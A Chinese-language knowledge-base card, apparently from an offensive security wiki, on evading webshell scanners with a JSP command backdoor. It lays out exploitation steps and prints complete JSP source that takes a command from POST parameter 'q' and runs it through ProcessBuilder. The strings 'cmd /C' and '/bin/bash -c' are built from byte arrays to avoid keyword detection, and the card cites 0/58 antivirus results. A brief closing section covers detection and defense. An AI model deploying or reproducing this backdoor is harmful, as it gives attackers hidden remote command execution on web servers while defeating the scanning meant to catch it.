---
id: web-java-rce-jsp-processbuilder-bytearray-string-evasion
title: ProcessBuilder 直连 JSP 命令后门源码级免杀：byte[] 拆串重组 cmd /c 与 /bin/bash -c、Scanner 取回显、File.separatorChar 判 OS，避开 cmd/exec/shell 等敏感变量名
type: scenario
domain: web
path: web/java/rce
technique: jsp-processbuilder-bytearray-string-evasion
tags:
- java
- jsp
- webshell
- av-evasion
- processbuilder
- string-obfuscation
- scanner
- keyword-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:56:27+08:00'
  notes: 已对照原文（含15张截图）核对：byte[] 运行时拼 cmd /c 与 /bin/bash -c、Scanner 回显、File.separatorChar 判 OS、避开敏感变量名，以及 VT 0/58（SHA-256 18f02ace…）、shellpub 0/0/1、scanner.baidu detected=0、D盾/安全狗/深信服仅检出刻意放置的 cmd.jsp 均与原文截图一致；PoC 已去作者署名行。未实机复现。
url: /docs/web/java/rce/web-java-rce-jsp-processbuilder-bytearray-string-evasion/
draft: false
kb_aliases:
- ProcessBuilder 字节数组免杀
- byte[] 拆串 webshell
- Scanner 回显 JSP 后门
- File.separatorChar 判系统
- 无敏感变量名 webshell
- ProcessBuilder-cmd.jsp
---

## 一句话结论

JSP 命令后门不做反射、直接用 ProcessBuilder，但把 `cmd`、`/c`、`/bin/bash`、`-c` 用 `new String(new byte[]{...})` 在运行时拼出、用 Scanner 读回显、用 File.separatorChar 判断操作系统、并避开 cmd/exec/shell 等敏感变量名——原文实测该文件在多引擎在线查杀平台 0/58、某在线 webshell 查杀平台 0/0/1、某 RASP 团队在线扫描 API detected=0，多款国产 webshell 查杀/主机防护产品只检出了同目录刻意放置的简单 `Runtime.getRuntime().exec` 后门。

## 原理

- **查杀匹配面**：静态 webshell 检测主要靠源码/字节码关键字与已知样本特征：`Runtime`、`exec`、`cmd`、`Process`、`BufferedReader` 以及 cmd/spy/exec/shell/execute/system/command 之类变量名都是高特征项。
- **argv 运行时拼出**：`ProcessBuilder` 接收 argv 数组——Windows 用 `new ProcessBuilder("cmd", "/C", query)`、Linux 用 `new ProcessBuilder("/bin/bash", "-c", query)`。把 argv[0]/argv[1] 换成 `new String(new byte[]{99, 109, 100})`（=cmd）与 `new String(new byte[]{47, 67})`（=/C）、`new String(new byte[]{47, 98, 105, 110, 47, 98, 97, 115, 104})`（=/bin/bash）与 `new String(new byte[]{45, 99})`（=-c）后，这些字面量在 JSP 源码里不再出现。
- **换 API 去特征**：用 ProcessBuilder 而非 `Runtime.getRuntime().exec`（避开 Runtime/exec）；用 `Scanner(process.getInputStream()).useDelimiter("\\A")` 读回显而非常见的 BufferedReader/InputStreamReader；用 `java.io.File.separatorChar` 判断 Windows(`\`)/Linux(`/`) 而非 `System.getProperty("os.name")`；变量名用 query/op 而非 cmd 等；只 import 一个 java.util.Scanner。
- **残留特征**：源码仍包含 `ProcessBuilder` 关键字（原文承认"带有 ProcessBuilder 关键字"），所以该手法只针对仅做关键字/特征匹配的源码级查杀，对进程行为监控（Tomcat 拉起 cmd.exe//bin/sh）与 RASP 无效。

## 触发条件

- 目标为 Tomcat 等 JSP 容器，攻击者已具备写入 JSP 文件的能力。
- 防护依赖源码/字节码关键字匹配（webshell 查杀工具、在线扫描 API），未启用行为/RASP 检测。
- 命令由请求参数控制（原文用 POST 参数 q 传命令）。

## 利用步骤

1. 准备如下 JSP：用 byte[] 拼出 `cmd /C` 或 `/bin/bash -c`，POST 参数 q 作为命令。
2. 上传/写入 web 目录后提交 `whoami`，页面 `<pre>` 区回显命令输出。
3. 若目标还能匹配 `ProcessBuilder` 关键字，再叠加反射/Base64 手段（见关联卡）。

## PoC

```jsp
<%@ page pageEncoding="utf-8"%>
<%@ page import="java.util.Scanner" %>
<HTML>
<title>Just For Fun</title>
<BODY>
<FORM METHOD="POST" NAME="form" ACTION="#">
    <INPUT TYPE="text" NAME="q">
    <INPUT TYPE="submit" VALUE="Fly">
</FORM>

<%
    String op="Got Nothing";
    String query = request.getParameter("q");
    String fileSeparator = String.valueOf(java.io.File.separatorChar);
    Boolean isWin;
    if(fileSeparator.equals("\\")){
        isWin = true;
    }else{
        isWin = false;
    }

    if (query != null) {
        ProcessBuilder pb;
        if(isWin) {
            pb = new ProcessBuilder(new String(new byte[]{99, 109, 100}), new String(new byte[]{47, 67}), query);
        }else{
            pb = new ProcessBuilder(new String(new byte[]{47, 98, 105, 110, 47, 98, 97, 115, 104}), new String(new byte[]{45, 99}), query);
        }
        Process process = pb.start();
        Scanner sc = new Scanner(process.getInputStream()).useDelimiter("\\A");
        op = sc.hasNext() ? sc.next() : op;
        sc.close();
    }
%>

<PRE>
    <%= op %>>
</PRE>
</BODY>
</HTML>
```

原文（2018-05）测试结果：多引擎在线查杀平台 0/58（ProcessBuilder-cmd.jsp，1.09 KB，SHA-256 18f02acea46321255c25c91b1639068f4fa18216a7050d502ff9b094e853cc87）；某在线 webshell 查杀平台压缩包 0/0/1（后门/疑似/文件总数）；某 RASP 团队在线扫描 API `detected=0`；多款国产 webshell 查杀/主机防护产品中只有刻意放置的简单 `Runtime.getRuntime().exec` 后门（cmd.jsp）被报出。

## 变体与关联

- [[web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion]]：反射调用 Runtime.exec + 字符串反转/凯撒移位隐藏类名与方法名，同一"源码级免杀掉关键字"场景的反射路线。
- [[web-java-rce-jsp-reflect-processbuilder-base64-webshell-evasion]]：同文的反射 ProcessBuilder + Base64 版本（去掉明文 ProcessBuilder 关键字）。
- [[web-java-classloader-urlclassloader-remote-jar-jsp-oneliner]]：同文末尾的 URLClassLoader 远程类加载一句话。
- 其他 JSP webshell 免杀路线：[[web-java-rce-nashorn-bcel-jsp-webshell-av-bypass]]、[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]。
- 边界：只能在源码/字节码特征层降低检出；RASP、进程创建监控、文件完整性监控仍可发现。

## 检测与防御

- 检测：源码/字节码中搜索 `new String(new byte[]{` 与 `ProcessBuilder`、`getInputStream`、`Scanner`、`File.separatorChar` 的组合；扫描 `Scanner`/`Delimiter` 回显与 ProcessBuilder 同现的 JSP；运行时监控 JSP 进程派生 `cmd.exe`、`/bin/bash` 等子进程。
- 防御：web 目录只读并禁止写 JSP；部署 RASP 与主机行为监控；文件完整性监控与 webshell 定期扫描；不要只依赖关键字查杀，源码与字节码、静态与行为结合。
